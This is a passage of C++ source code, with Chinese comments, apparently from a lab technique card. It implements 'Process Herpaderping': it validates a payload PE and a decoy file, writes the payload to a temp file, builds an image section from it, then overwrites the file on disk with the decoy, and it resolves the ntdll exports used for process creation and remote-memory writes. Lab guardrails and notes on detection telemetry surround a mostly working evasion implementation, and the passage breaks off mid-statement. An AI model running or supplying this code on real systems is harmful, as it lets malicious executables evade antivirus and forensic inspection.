// 单次写入不超过 16 MiB 以避免 DWORD 转换溢出，失败时 e 为 GetLastError 或 ERROR_WRITE_FAULT。
bool write_all(HANDLE h, const std::vector<uint8_t>& data, DWORD& e) {
// 从缓冲偏移 0 开始。
    size_t off = 0;
    while (off < data.size()) {
// 每次写入 min(剩余字节, 16 MiB)，避免 DWORD 转换溢出并显式处理短写。
        // 单次写入不超过 16 MiB，避免 DWORD 转换溢出，并显式处理短写。
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(data.size() - off, 16ULL * 1024 * 1024)), got = 0;
// WriteFile 失败时保留 Win32 错误码并返回 false。
        if (!WriteFile(h, data.data() + off, chunk, &got, nullptr)) { e = GetLastError(); return false; }
// 零字节写入或超出请求长度都按 ERROR_WRITE_FAULT 拒绝。
        if (got == 0 || got > chunk) { e = ERROR_WRITE_FAULT; return false; }
// 按实际写入字节数前移偏移。
        off += got;
    }
// 全部字节写完，置 e=0 并返回成功。
    e = 0; return true;
}
```
条件：见卡头前提；本段另需进程可读取自备测试文件，写句柄有效；无额外系统权限要求。
检测/噪声：load_file 打开并读取自备测试文件属于本地文件访问，可被文件审计或 EDR 文件读取遥测记录；其余函数为纯内存计算，无独立系统行为。

### 9. PE32+ 头解析与安全校验

本段实现 parse_pe64：只读校验 DOS/NT 签名、AMD64、PE32+、非 DLL、可选头关键字段、SizeOfImage/对齐/入口/子系统合理性、数据目录与节表范围，并拒绝含导入目录、延迟导入或 CLR 头的载荷。输入为只读文件字节缓冲，输出为 PeInfo 和失败原因；任何结构性不符都返回 false，由 run_selftest/run_herpaderp 归 E_VERIFY（退出 3），不执行 PE 代码也不修改输入缓冲。

```cpp
// ProcessHerpaderping.cpp 第 9/16 段：PE32+ 头解析与安全校验
// ---------- PE32+ 头校验（只读，不执行） ----------
// PeInfo：从 PE32+ 解析出的只读元数据，供校验、Section 入口核对与 PEB 基址比对使用；
// 字段来自 DOS/NT 头、可选头（ImageBase、对齐、SizeOfImage/Headers、入口、子系统）与数据目录（导入/重定位/延迟导入/CLR）。
struct PeInfo {
    uint64_t image_base = 0;
    uint32_t size_of_image = 0, size_of_headers = 0, entry_rva = 0;
    uint32_t sec_align = 0, file_align = 0;
    uint16_t subsystem = 0, characteristics = 0, num_sections = 0;
    size_t sec_off = 0;
    uint32_t import_rva = 0, import_size = 0, delay_rva = 0, clr_rva = 0;
};
// PE32+ 可选头关键偏移：Magic +0、Entry +0x10、ImageBase +0x18、SectionAlign +0x20、FileAlign +0x24、
// SizeOfImage +0x38、SizeOfHeaders +0x3C、Subsystem +0x44、NumberOfRvaAndSizes +0x6C、DataDirectory[16] +0x70。
// PE32+ 可选头偏移：Magic +0、Entry +0x10、ImageBase +0x18、SectionAlign +0x20、
// FileAlign +0x24、SizeOfImage +0x38、SizeOfHeaders +0x3C、Subsystem +0x44、
// NumberOfRvaAndSizes +0x6C、DataDirectory[16] +0x70。
// parse_pe64：解析并校验 PE32+/AMD64 非 DLL 可执行文件头，只读输入缓冲、不修改也不执行。
// 输入 b 与输出 p、err；返回 true 表示所有结构、范围与安全约束通过；false 时 err 给出原因，由调用方归 E_VERIFY(3)。
// 校验顺序：DOS 头 -> NT/COFF -> 可选头 -> 数据目录 -> 节表。
bool parse_pe64(const std::vector<uint8_t>& b, PeInfo& p, std::string& err) {
// 至少包含完整 DOS 头且起始为 MZ（0x5A4D）。
    if (b.size() < 0x40 || rd16(b, 0) != 0x5A4D) { err = "missing DOS MZ"; return false; }
// e_lfanew 必须 ≥0x40、≤16 MiB，且其后至少 136 字节 NT 头未被截断。
    uint32_t lfanew = rd32(b, 0x3C);
    if (lfanew < 0x40 || lfanew > 0x1000000 || static_cast<uint64_t>(lfanew) + 136 > b.size()) {
        err = "invalid e_lfanew or truncated NT headers"; return false;
    }
    size_t nt = lfanew;
// PE 签名必须为 0x00004550（PE\0\0）。
    if (rd32(b, nt) != 0x00004550) { err = "missing PE\\0\\0"; return false; }
// 读取 Machine、可选头长度、节数量与 COFF 特征。
    uint16_t machine = rd16(b, nt + 4), opt_size = rd16(b, nt + 20);
    p.num_sections = rd16(b, nt + 6); p.characteristics = rd16(b, nt + 22);
// 拒绝非 AMD64、节数为 0 或 >96、可选头非 0xF0、非可执行或 DLL。
    if (machine != IMAGE_FILE_MACHINE_AMD64 || p.num_sections == 0 || p.num_sections > 96 ||
        opt_size != 0xF0 || !(p.characteristics & IMAGE_FILE_EXECUTABLE_IMAGE) ||
        (p.characteristics & IMAGE_FILE_DLL)) {
        err = "not an AMD64 PE32+ non-DLL executable, or invalid section count"; return false; }
// 可选头从 COFF 头（20 字节）之后开始。
    size_t opt = nt + 24; // COFF 头 20 字节
// 可选头必须完整落在文件范围内。
    if (opt + opt_size > b.size()) { err = "truncated optional header"; return false; }
// Magic 必须为 0x20B（PE32+）。
    if (rd16(b, opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "optional magic != 0x20B"; return false; }
// 读取入口 RVA、首选 ImageBase、节/文件对齐、SizeOfImage/Headers 与子系统。
    p.entry_rva = rd32(b, opt + 0x10); p.image_base = rd64(b, opt + 0x18);
    p.sec_align = rd32(b, opt + 0x20); p.file_align = rd32(b, opt + 0x24);
    p.size_of_image = rd32(b, opt + 0x38); p.size_of_headers = rd32(b, opt + 0x3C);
    p.subsystem = rd16(b, opt + 0x44);
// 首选基址须在用户态低半区，避免把系统 DLL 区当作自备测试 PE。
    // 首选基址须落在用户态低半区，避免把系统 DLL 区当作自备测试 PE。
    if (p.image_base < 0x10000ULL || p.image_base > 0x00007FFF0000ULL) { err = "implausible ImageBase"; return false; }
// NumberOfRvaAndSizes 至少 16，保证 16 项数据目录可读。
    if (rd32(b, opt + 0x6C) < 16) { err = "NumberOfRvaAndSizes < 16"; return false; }
// 合理性：节对齐≥0x1000 且为 2 的幂、文件对齐 0x200..0x10000 且为 2 的幂且不大于节对齐，
// SizeOfImage 0x1000..64 MiB 且按节对齐取整、不小于头大小，入口非 0 且在映像内，子系统为控制台或 GUI。
    if (p.sec_align < 0x1000 || !is_pow2(p.sec_align) || p.file_align < 0x200 ||
        p.file_align > 0x10000 || !is_pow2(p.file_align) || p.sec_align < p.file_align ||
        p.size_of_image < 0x1000 || p.size_of_image > kMaxFileBytes ||
        (p.size_of_image % p.sec_align) != 0 || p.size_of_image < p.size_of_headers ||
        p.entry_rva == 0 || p.entry_rva >= p.size_of_image ||
        (p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_CUI && p.subsystem != IMAGE_SUBSYSTEM_WINDOWS_GUI)) {
        err = "implausible SizeOfImage/alignment/entry/subsystem"; return false; }
// 节表紧随可选头；SizeOfHeaders 必须容纳全部节表、不超过 SizeOfImage 与文件长度。
    p.sec_off = opt + opt_size;
    uint64_t hdr_end = static_cast<uint64_t>(p.sec_off) + static_cast<uint64_t>(p.num_sections) * 40;
    if (p.size_of_headers < hdr_end || p.size_of_headers > p.size_of_image ||
        p.size_of_headers > b.size()) { err = "implausible SizeOfHeaders"; return false; }
// dir_rva/dir_sz lambda：从 DataDirectory 第 i 项分别取 RVA 与大小，每项 8 字节。
    auto dir_rva = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8); };
    auto dir_sz = [&](size_t i) { return rd32(b, opt + 0x70 + i * 8 + 4); };
// 读取导入目录的 RVA/大小与延迟导入、CLR 头目录 RVA。
    p.import_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_IMPORT); p.import_size = dir_sz(IMAGE_DIRECTORY_ENTRY_IMPORT);
    p.delay_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT); p.clr_rva = dir_rva(IMAGE_DIRECTORY_ENTRY_COM_DESCRIPTOR);
// 由 Section 创建进程并直接跳入口，用户态加载器不会解析导入或重定位，故拒绝含导入/CLR 的 PE。
    // 由 Section 创建进程并直接跳入口，用户态加载器不会解析导入或重定位，故拒绝有导入/CLR 的 PE。
    if (p.import_rva || p.import_size || p.delay_rva || p.clr_rva) {
        err = "payload has imports/delay imports/CLR header; use a minimal PE without external imports"; return false; }
// 逐节校验：按值拷贝 40 字节节头避免未对齐访问。
    for (size_t i = 0; i < p.num_sections; ++i) {
        IMAGE_SECTION_HEADER sh{};
        std::memcpy(&sh, b.data() + p.sec_off + i * 40, sizeof(sh)); // 按值拷贝，避免未对齐访问
// 节内存跨度取 VirtualSize 与 SizeOfRawData 的较大者再按节对齐向上取整。
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), p.sec_align);
// 节 RVA 不得落入头区域、必须节对齐、跨度非零且不越过 SizeOfImage；
// 有原始数据时文件偏移必须文件对齐且数据不越过文件长度。
        if (sh.VirtualAddress < p.size_of_headers || (sh.VirtualAddress % p.sec_align) != 0 ||
            span == 0 || static_cast<uint64_t>(sh.VirtualAddress) + span > p.size_of_image ||
            (sh.SizeOfRawData > 0 && ((sh.PointerToRawData % p.file_align) != 0 ||
             static_cast<uint64_t>(sh.PointerToRawData) + sh.SizeOfRawData > b.size()))) {
            err = "section RVA/file offset out of bounds"; return false;
        }
    }
// 全部节与结构校验通过。
    return true;
}
```
条件：见卡头前提；本段为纯内存解析，不执行 PE 代码，也不修改输入缓冲。
检测/噪声：无独立行为，随离线自检与主流程触发；解析只读本地文件字节，不产生系统遥测事件。

### 10. 诱饵校验、系统目录护栏、临时路径派生与 ntdll 导出解析

本段用 validate_decoy 拒绝空、超 64 MiB 或以 MZ 开头的诱饵，用 in_protected_dir 拒绝 Windows/System32/Program Files 下的路径，用 make_target_path 在同目录派生 .herp.tmp 且拒绝覆盖既有文件，并用 resolve_nt 从已加载的 ntdll.dll 解析九个导出。护栏命中或文件不可读由调用方退出 1，ntdll 解析失败退出 2；所有失败均不创建子进程。

```cpp
// ProcessHerpaderping.cpp 第 10/16 段：诱饵校验、系统目录护栏、临时路径派生与 ntdll 导出解析
// validate_decoy：校验诱饵非空、≤64 MiB 且前两字节不是 MZ；输入字节与错误文本，返回 false 时 err 给出原因，
// 由调用方归 E_VERIFY(3)，避免把第二个可执行文件当诱饵。
bool validate_decoy(const std::vector<uint8_t>& b, std::string& err) {
// 大小必须在 1 B..64 MiB。
    if (b.empty() || b.size() > kMaxFileBytes) { err = "decoy size out of range (1 B..64 MiB)"; return false; }
// 以 MZ 开头视为 PE 类可执行文件，按 E_VERIFY 拒绝。
    if (b.size() >= 2 && b[0] == 'M' && b[1] == 'Z') { err = "decoy starts with MZ; use a non-PE file"; return false; }
// 诱饵内容合法。
    return true;
}
// 护栏：拒绝系统目录与 Program Files 下的文件，确保操作对象只是自备靶场文件。
// 护栏：拒绝系统目录与 Program Files 下的文件，确保操作对象只是自备靶场文件。
// in_protected_dir：判断路径是否位于 Windows 目录、System32 或 Program Files(x86) 之下；
// 输入 UTF-16 路径，返回 true 表示命中，由调用方按 E_ARG 退出 1；比较不区分大小写且要求目录边界，避免仅前缀相同的目录误判。
bool in_protected_dir(const std::wstring& path) {
    wchar_t d[MAX_PATH + 1]{};
// under lambda：要求 root 非空、前缀不区分大小写相同，且路径长度相等或以反斜杠进入子路径。
    auto under = [&](const std::wstring& root) {
        return !root.empty() && !_wcsnicmp(path.c_str(), root.c_str(), root.size()) &&
               (path.size() == root.size() || path[root.size()] == L'\\');
    };
// 依次检查 Windows 目录、System32 与两个 Program Files 环境变量；目录 API 返回长度有效（未截断）才比较。
    DWORD n = GetWindowsDirectoryW(d, MAX_PATH); if (n > 0 && n < MAX_PATH && under(d)) return true;
    n = GetSystemDirectoryW(d, MAX_PATH); if (n > 0 && n < MAX_PATH && under(d)) return true;
    const wchar_t* vars[] = {L"ProgramFiles", L"ProgramFiles(x86)"};
    for (const wchar_t* var : vars) { DWORD len = GetEnvironmentVariableW(var, d, MAX_PATH); if (len > 0 && len < MAX_PATH && under(d)) return true; }
// 三个来源都未命中。
    return false;
}
// make_target_path：由 <PAYLOAD_PE> 派生同目录 .herp.tmp 路径；输入 payload，输出 target。
// 长度超 260 或目标已存在返回 false；CREATE_NEW 保证不覆盖既有文件，原 PE 只读不改。
// 由 <PAYLOAD_PE> 派生同目录临时副本路径；CREATE_NEW 拒绝覆盖既有文件，原 PE 只读不改。
bool make_target_path(const std::wstring& payload, std::wstring& target) {
// 在载荷路径后附加 .herp.tmp 后缀。
    target = payload + L".herp.tmp";
// 派生路径超 260 字符拒绝。
    if (target.size() > kMaxPathChars) return false;
// GetFileAttributesW 仅当返回 INVALID_FILE_ATTRIBUTES 且 GetLastError 为 ERROR_FILE_NOT_FOUND 才允许继续。
    DWORD attr = GetFileAttributesW(target.c_str());
    return attr == INVALID_FILE_ATTRIBUTES && GetLastError() == ERROR_FILE_NOT_FOUND;
}
// resolve_nt：从当前进程已加载的 ntdll.dll 运行时解析九个导出地址，避免链接 ntdll.lib。
// 输入/输出 NtApi；全部非空返回 true，否则调用方按 E_INTERNAL 退出 2（此时尚未创建子进程与文件）。
bool resolve_nt(NtApi& a) {
// GetModuleHandleW 不增加引用计数，无需释放。
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll"); if (!ntdll) return false;
// 逐个 GetProcAddress 填入函数指针：建节/查节、建进程/查 PBI。
    a.create_section = reinterpret_cast<FnCreateSection>(GetProcAddress(ntdll, "NtCreateSection"));
    a.query_section = reinterpret_cast<FnQuerySection>(GetProcAddress(ntdll, "NtQuerySection"));
    a.create_process_ex = reinterpret_cast<FnCreateProcessEx>(GetProcAddress(ntdll, "NtCreateProcessEx"));
    a.query = reinterpret_cast<FnQueryInfo>(GetProcAddress(ntdll, "NtQueryInformationProcess"));
// 填入读/写内存与分配/释放内存函数指针。
    a.read = reinterpret_cast<FnReadMem>(GetProcAddress(ntdll, "NtReadVirtualMemory"));
    a.write = reinterpret_cast<FnWriteMem>(GetProcAddress(ntdll, "NtWriteVirtualMemory"));
    a.alloc = reinterpret_cast<FnAllocMem>(GetProcAddress(ntdll, "NtAllocateVirtualMemory"));
    a.free = reinterpret_cast<FnFreeMem>(GetProcAddress(ntdll, "NtFreeVirtualMemory"));
// 填入 NtCreateThreadEx 函数指针。
    a.create_thread_ex = reinterpret_cast<FnCreateThreadEx>(GetProcAddress(ntdll, "NtCreateThreadEx"));
// 九个函数指针全部非空才算成功。
    return a.create_section && a.query_section && a.create_process_ex && a.query && a.read &&
           a.write && a.alloc && a.free && a.create_thread_ex;
}
```
条件：见卡头前提；本段另需系统已加载 ntdll.dll（Windows 默认状态），payload/decoy 路径已通过 UTF-8 与 260 字符校验。
检测/噪声：GetFileAttributesW 属于本地元数据查询；GetModuleHandleW/GetProcAddress 查询 ntdll 导出在正常进程加载中普遍存在，不单独对应注入行为。

### 11. 句柄与文件守卫及离线自检

本段定义 HandleCloser、TargetCleanup 与 ParamsGuard 三个 RAII 守卫，并实现 run_selftest：只加载两份文件、解析 PE 头与校验诱饵，输出 selftest.begin/selftest.log/selftest.ok，不写文件、不调用任何 NT API。读取文件失败返回 1，PE 或诱饵校验失败返回 3（E_VERIFY），全部通过返回 0；守卫保证失败路径关闭句柄、释放远程页并删除可能残留的临时文件。

```cpp
// ProcessHerpaderping.cpp 第 11/16 段：句柄与文件守卫及离线自检
// ---------- RAII 句柄与残留文件清理 ----------
// HandleCloser：RAII 句柄包装；析构时关闭非 nullptr 且非 INVALID_HANDLE_VALUE 的句柄，禁止拷贝避免重复关闭。
struct HandleCloser {
    HANDLE h = nullptr;
// 默认构造为空句柄，或接管已有句柄。
    explicit HandleCloser(HANDLE v = nullptr) : h(v) {}
// 析构：仅在句柄有效时 CloseHandle。
    ~HandleCloser() { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); }
// 禁止拷贝构造与拷贝赋值。
    HandleCloser(const HandleCloser&) = delete; HandleCloser& operator=(const HandleCloser&) = delete;
// reset：先关闭旧句柄，再更新为 v。
    void reset(HANDLE v = nullptr) { if (h && h != INVALID_HANDLE_VALUE) CloseHandle(h); h = v; }
// get：返回当前句柄供 API 调用使用。
    HANDLE get() const { return h; }
};
// TargetCleanup：声明早于句柄守卫，析构晚于句柄关闭，保证删除临时文件时无句柄占用；path 非空才调用 DeleteFileW。
// 声明早于句柄守卫，析构晚于句柄关闭，保证删除临时文件时无句柄占用。
struct TargetCleanup { std::wstring path; ~TargetCleanup() { if (!path.empty()) DeleteFileW(path.c_str()); } };
// ParamsGuard：RAII 释放远端参数页；持有进程句柄、远程基址与 NtFreeVirtualMemory 指针，析构时以 MEM_RELEASE 释放。
struct ParamsGuard {
// proc 为子进程句柄，ptr 为远程参数块基址，free_fn 为解析出的 NtFreeVirtualMemory。
    HANDLE proc = nullptr; PVOID ptr = nullptr; FnFreeMem free_fn = nullptr;
// 析构：三项均有效时调用 free_fn(proc, &ptr, &sz, MEM_RELEASE)，MEM_RELEASE 时大小参数为 0。
    ~ParamsGuard() { if (proc && ptr && free_fn) { SIZE_T sz = 0; free_fn(proc, &ptr, &sz, MEM_RELEASE); } }
};
// run_selftest：--selftest 的离线校验流程，只读文件、解析 PE 头与诱饵，不写文件、不调用任何 NT API。
// 输入：已合并的 Options 与 payload/decoy 的 UTF-16 路径 pw/dw。输出：selftest.begin、失败时的 selftest.log（ERROR，带 E_VERIFY 短码与原因）、
// 成功时的样例 selftest.log（INFO，bytes=92）与 selftest.ok（INFO，含路径与诱饵前缀）。返回值：0 全通过、1 文件读取失败、3 PE/诱饵校验失败。
int run_selftest(const Options& o, const std::wstring& pw, const std::wstring& dw) {
// 起始事件声明处于离线自检，不触碰任何进程与文件写入。
    emit_log("INFO", "selftest.begin", 0, "offline self-test started; no file written and no NT API called");
// 准备输入缓冲、Win32 错误码、PeInfo 与错误文本。
    std::vector<uint8_t> pb, db; DWORD e = 0; PeInfo p; std::string err;
// payload 文件读取失败直接返回 1。
    if (!load_file(pw, pb, e)) return 1;
// payload PE 头解析失败：写 ERROR 日志并返回 3（E_VERIFY）。
    if (!parse_pe64(pb, p, err)) { emit_log("ERROR", "selftest.log", 3, "payload PE check failed", err_code("E_VERIFY", err)); return 3; }
// decoy 文件读取失败直接返回 1。
    if (!load_file(dw, db, e)) return 1;
// 诱饵校验失败：写 ERROR 日志并返回 3（E_VERIFY）。
    if (!validate_decoy(db, err)) { emit_log("ERROR", "selftest.log", 3, "decoy check failed", err_code("E_VERIFY", err)); return 3; }
// 两个文件均通过后输出一行固定样例日志（bytes=92 仅作演示）。
    emit_log("INFO", "selftest.log", 0, "log line format ok", "", 92);
// 成功事件只记录路径、诱饵前 8 字节与长度，不写完整内容或哈希原文。
    emit_log("INFO", "selftest.ok", 0, "config, payload PE and decoy verified: payload=" + o.payload +
             " decoy=" + o.decoy + " decoy_head=" + head_hex(db) + " decoy_bytes=" + std::to_string(db.size()));
// 全部通过返回 0。
    return 0;
}
```
条件：见卡头前提；本段另需两个自备文件可读且 payload 为 AMD64 PE32+、decoy 非 PE；--selftest 可在未开启注入权限的隔离账户下运行。
检测/噪声：只产生本程序自产日志（selftest.*）与本地文件读取；不产生进程创建、跨进程写入、远程线程或模块加载事件。


### 12. 辅助函数 herp_stage：输入校验、建节与磁盘诱饵覆写

本段把原 run_herpaderp 的前半段抽成静态辅助函数 herp_stage：护栏与两份输入校验 → 派生 .herp.tmp → 解析九个 ntdll 导出 → 写 PE 并建 SEC_IMAGE Section 核对入口 → 关闭写句柄、重开覆写为诱饵并回读核对。pp/target/api 与五个句柄守卫由调用方持有并回填，保证句柄跨阶段存活且析构顺序不变；失败返回 1/2/3/4 并写对应 ERROR 事件。

```cpp
// ProcessHerpaderping.cpp 第 12/16 段：辅助函数 herp_stage：输入校验、建节与磁盘诱饵覆写
// herp_stage：主流程前半段——校验两份输入、派生 .herp.tmp、解析 ntdll 导出、写 PE 建 SEC_IMAGE Section、
// 关闭写句柄后以共享标志重开覆写为诱饵并回读核对。
// 输入：pw/dw 为 payload/decoy 的 UTF-16 路径；fail 为统一失败记录函数；pp/target/cleanup/api/hFile/hSection/e 由调用方持有并回填。
// 返回值：0 表示映像已建好且磁盘已覆写为诱饵；失败返回 1（参数/文件/路径）、2（API/写失败）、3（PE/诱饵/回读校验）、4（权限/共享冲突）。
static int herp_stage(const std::wstring& pw, const std::wstring& dw,
                      int (*fail)(int, const char*, const std::string&, const char*),
                      PeInfo& pp, std::wstring& target, TargetCleanup& cleanup,
                      NtApi& api, HandleCloser& hFile, HandleCloser& hSection,
                      HandleCloser& hOver, HandleCloser& hCheck, DWORD& e) {
// 护栏：拒绝系统目录/Program Files 下的 payload 或 decoy，避免触碰系统文件。
    if (in_protected_dir(pw) || in_protected_dir(dw))
        return fail(1, "fatal", "E_ARG: payload_pe/decoy_file must be self-provided lab files outside system directories", "E_ARG");
    // 两份输入文件的校验：PE 头完整性 + 诱饵非 PE、大小与首字节前缀。
    std::vector<uint8_t> payload_bytes, decoy_bytes; std::string err;
// payload 读取失败：退出 1，短码 E_NOT_FOUND。
    if (!load_file(pw, payload_bytes, e)) return fail(1, "fatal", "payload_pe not readable: " + win_err(e), "E_NOT_FOUND");
// decoy 读取失败：退出 1，短码 E_NOT_FOUND。
    if (!load_file(dw, decoy_bytes, e)) return fail(1, "fatal", "decoy_file not readable: " + win_err(e), "E_NOT_FOUND");
// payload PE 校验失败：退出 3，短码 E_VERIFY。
    if (!parse_pe64(payload_bytes, pp, err)) return fail(3, "fatal", "payload_pe invalid: " + err, "E_VERIFY");
// 诱饵校验失败：退出 3，短码 E_VERIFY。
    if (!validate_decoy(decoy_bytes, err)) return fail(3, "fatal", "decoy_file invalid: " + err, "E_VERIFY");
// 计算诱饵的本地 FNV-1a 校验值，供覆写后回读比对。
    const uint64_t decoy_sum = fnv1a(decoy_bytes);
// 记录载荷 PE 摘要（SizeOfImage、节数、入口 RVA、首选基址）与字节数。
    emit_log("INFO", "pe.payload", 0, "PE32+ AMD64 verified: size_of_image=" + hex64(pp.size_of_image) +
             " sections=" + std::to_string(pp.num_sections) + " entry_rva=" + hex64(pp.entry_rva) +
             " preferred_base=" + hex64(pp.image_base), "", static_cast<long long>(payload_bytes.size()));
    emit_log("INFO", "decoy.checked", 0, "decoy non-PE verified: head_hex=" + head_hex(decoy_bytes) +
             " fnv1a=" + hex64(decoy_sum) +
             (decoy_bytes.size() == payload_bytes.size() ? " (same length as payload; size-based detection weakened)" : ""),
             "", static_cast<long long>(decoy_bytes.size()));
// 派生瞬时映像文件路径；原 <PAYLOAD_PE> 只读不改。
// 派生路径无效或已存在（或落在系统目录）即拒绝，不覆盖既有文件。
    if (!make_target_path(pw, target) || in_protected_dir(target))
        return fail(1, "fatal", "E_ARG: derived target path invalid or already exists; delete leftover .herp.tmp after review", "E_ARG");
// 登记清理守卫；之后任何失败返回都会删除 .herp.tmp。
    cleanup.path = target;
// 解析九个 ntdll 导出；失败按 E_INTERNAL(2)，此时尚未创建子进程。
    if (!resolve_nt(api)) return fail(2, "fatal", "failed to resolve ntdll exports", "E_INTERNAL");
    emit_log("INFO", "api.resolved", 0, "ntdll NT API exports resolved");
// 步骤 1：创建临时文件并写入完整 PE。FILE_SHARE_READ 只允许并发读，为下一步重开留出条件。
// GENERIC_READ|GENERIC_WRITE|DELETE 与 CREATE_NEW：保证可建 SEC_IMAGE、可重开覆写与删除，且不覆盖既有文件。
    hFile.reset(CreateFileW(target.c_str(), GENERIC_READ | GENERIC_WRITE | DELETE,
                                   FILE_SHARE_READ, nullptr, CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr));
// 创建失败：拒绝访问归 4/E_PERM，其余归 2/E_INTERNAL；清空 cleanup.path 避免删除他人文件。
    if (hFile.get() == INVALID_HANDLE_VALUE) {
        e = GetLastError(); cleanup.path.clear();
        bool perm = (e == ERROR_ACCESS_DENIED);
        return fail(perm ? 4 : 2, "pe.written", "CreateFileW(CREATE_NEW) failed: " + win_err(e),
                    perm ? "E_PERM" : "E_INTERNAL");
    }
// 分块写完 PE 并 FlushFileBuffers，确保 Section 建立前磁盘缓存内容完整。
    if (!write_all(hFile.get(), payload_bytes, e) || !FlushFileBuffers(hFile.get())) {
// write_all 失败取其错误码，否则取 FlushFileBuffers 的 GetLastError。
        e = e ? e : GetLastError();
// 写或刷新失败按 E_INTERNAL(2) 返回。
        return fail(2, "pe.written", "payload write or flush failed: " + win_err(e), "E_INTERNAL");
    }
    emit_log("INFO", "pe.written", 0, "payload PE written and flushed to transient target",
             "", static_cast<long long>(payload_bytes.size()));
// 步骤 2：以 SEC_IMAGE(0x01000000) 建立映像 Section；要求写句柄可读且磁盘内容为合法 PE。
// 常见失败：STATUS_INVALID_IMAGE_FORMAT(0xC000007B) 与 STATUS_ACCESS_DENIED(0xC0000022)。
    HANDLE rawSection = nullptr;
// NtCreateSection 请求 SECTION_ALL_ACCESS 与 PAGE_READONLY，句柄来自已写完的临时文件。
    NTSTATUS st = api.create_section(&rawSection, SECTION_ALL_ACCESS, nullptr, nullptr,
                                     PAGE_READONLY, SEC_IMAGE, hFile.get());
// 建节失败：按 NTSTATUS 归类，权限 4、其余 2。
    if (st != kOk) {
        int rc = nt_rc(st);
// 记录失败原因，遇到非法映像格式额外标注 STATUS_INVALID_IMAGE_FORMAT。
        return fail(rc, "section.created", "NtCreateSection(SEC_IMAGE) failed: " + nt_err(st) +
                    (st == kInvalidImageFormat ? " (STATUS_INVALID_IMAGE_FORMAT)" : ""), rc == 4 ? "E_PERM" : "E_INTERNAL");
    }
// 把原始 Section 句柄交给 RAII 守卫，后续失败自动关闭。
    hSection.reset(rawSection);
// NtQuerySection(SectionImageInformation=1)：只依赖偏移 +0x00 的 TransferAddress（入口 RVA）。
// 128 字节缓冲覆盖不同 Windows 版本的 SECTION_IMAGE_INFORMATION 长度，不足返回 STATUS_INFO_LENGTH_MISMATCH(0xC0000004)。
// 对齐到 8 字节并清零查询缓冲，准备接收返回长度与入口 RVA。
    alignas(8) uint8_t sec_info[128]{}; SIZE_T sec_ret = 0; uint32_t transfer_rva = 0;
    st = api.query_section(hSection.get(), kSectionImageInformation, sec_info, sizeof(sec_info), &sec_ret);
    if (st == kOk && sec_ret >= sizeof(PVOID)) {
        uintptr_t tr = 0; std::memcpy(&tr, sec_info, sizeof(tr));
// 取低 32 位作为入口 RVA，高 32 位保留。
        transfer_rva = static_cast<uint32_t>(tr & 0xFFFFFFFFULL);
    }
// 查询失败或 TransferAddress 与 PE 头 AddressOfEntryPoint 不符即拒绝。
    if (st != kOk || transfer_rva != pp.entry_rva) {
// 长度类失败（INFO_LENGTH_MISMATCH/INVALID_PARAMETER）归 3/E_VERIFY，其余归 2。
        int rc = (st == kInfoLenMismatch || st == kInvalidParam) ? 3 : 2;
// 记录 ntstatus、实际 transfer 与期望值，便于核对映像解析结果。
        return fail(rc, "section.created", "NtQuerySection or TransferAddress mismatch: " + nt_err(st) +
                    " transfer=" + hex64(transfer_rva) + " expected=" + hex64(pp.entry_rva), rc == 3 ? "E_VERIFY" : "E_INTERNAL");
    }
// 记录 Section 已建立与核对通过的入口 RVA。
    emit_log("INFO", "section.created", 0, "SEC_IMAGE section created: transfer_rva=" + hex64(transfer_rva));
// 步骤 3：关闭首次文件句柄。Section 仍持有底层文件对象引用，关闭句柄是随后重开覆写的前提。
// 若保留仅允许 FILE_SHARE_READ 的写句柄，重开必然报 ERROR_SHARING_VIOLATION(32)。
    hFile.reset();
    emit_log("INFO", "file.closed", 0, "initial write handle closed; section reference retained");
// 步骤 4：以 FILE_SHARE_READ|WRITE|DELETE 重开并覆写为诱饵。TRUNCATE_EXISTING 先把长度置零并更新时间戳。
// 关联 Sysmon 11/2；若 NTFS 报 ERROR_USER_MAPPED_FILE(1224)，说明活动映像页或过滤驱动阻止原地覆写。
// 本卡按确定性失败清理，不静默留下半覆写文件。
    hOver.reset(CreateFileW(target.c_str(), GENERIC_WRITE,
                                   FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                   nullptr, TRUNCATE_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
// 重开失败：拒绝访问/共享冲突归 4/E_PERM，其余归 2/E_INTERNAL。
    if (hOver.get() == INVALID_HANDLE_VALUE) {
        e = GetLastError(); bool perm = (e == ERROR_ACCESS_DENIED || e == ERROR_SHARING_VIOLATION);
        return fail(perm ? 4 : 2, "decoy.overwritten", "reopen target for overwrite failed: " + win_err(e),
                    perm ? "E_PERM" : "E_INTERNAL");
    }
// 分块写入诱饵并 FlushFileBuffers，确保磁盘内容立即落盘。
    if (!write_all(hOver.get(), decoy_bytes, e) || !FlushFileBuffers(hOver.get())) {
// 写失败取写入错误码，否则取刷新错误码。
        e = e ? e : GetLastError();
// 记录失败原因，遇到 ERROR_USER_MAPPED_FILE 时额外标注时序提示。
        return fail(2, "decoy.overwritten", "decoy overwrite failed: " + win_err(e) +
                    (e == kErrorUserMappedFile ? " (ERROR_USER_MAPPED_FILE: image section/cache timing; see card notes)" : ""), "E_INTERNAL");
    }
// 关闭覆写句柄，避免影响随后回读。
    hOver.reset();
// 记录诱饵覆写完成与字节数。
    emit_log("INFO", "decoy.overwritten", 0, "target overwritten with decoy and flushed", "", static_cast<long long>(decoy_bytes.size()));
// 回读核对磁盘内容确为诱饵，避免短写或缓存异常造成错误判断。
// 以共享读/写/删除方式打开只读回读句柄。
    hCheck.reset(CreateFileW(target.c_str(), GENERIC_READ,
                                    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                    nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
// 准备存放回读字节的缓冲。
    std::vector<uint8_t> disk_bytes;
// 回读失败、长度不符或 FNV-1a 不符都按 E_VERIFY(3) 拒绝创建进程。
    if (hCheck.get() == INVALID_HANDLE_VALUE || !load_file(target, disk_bytes, e) ||
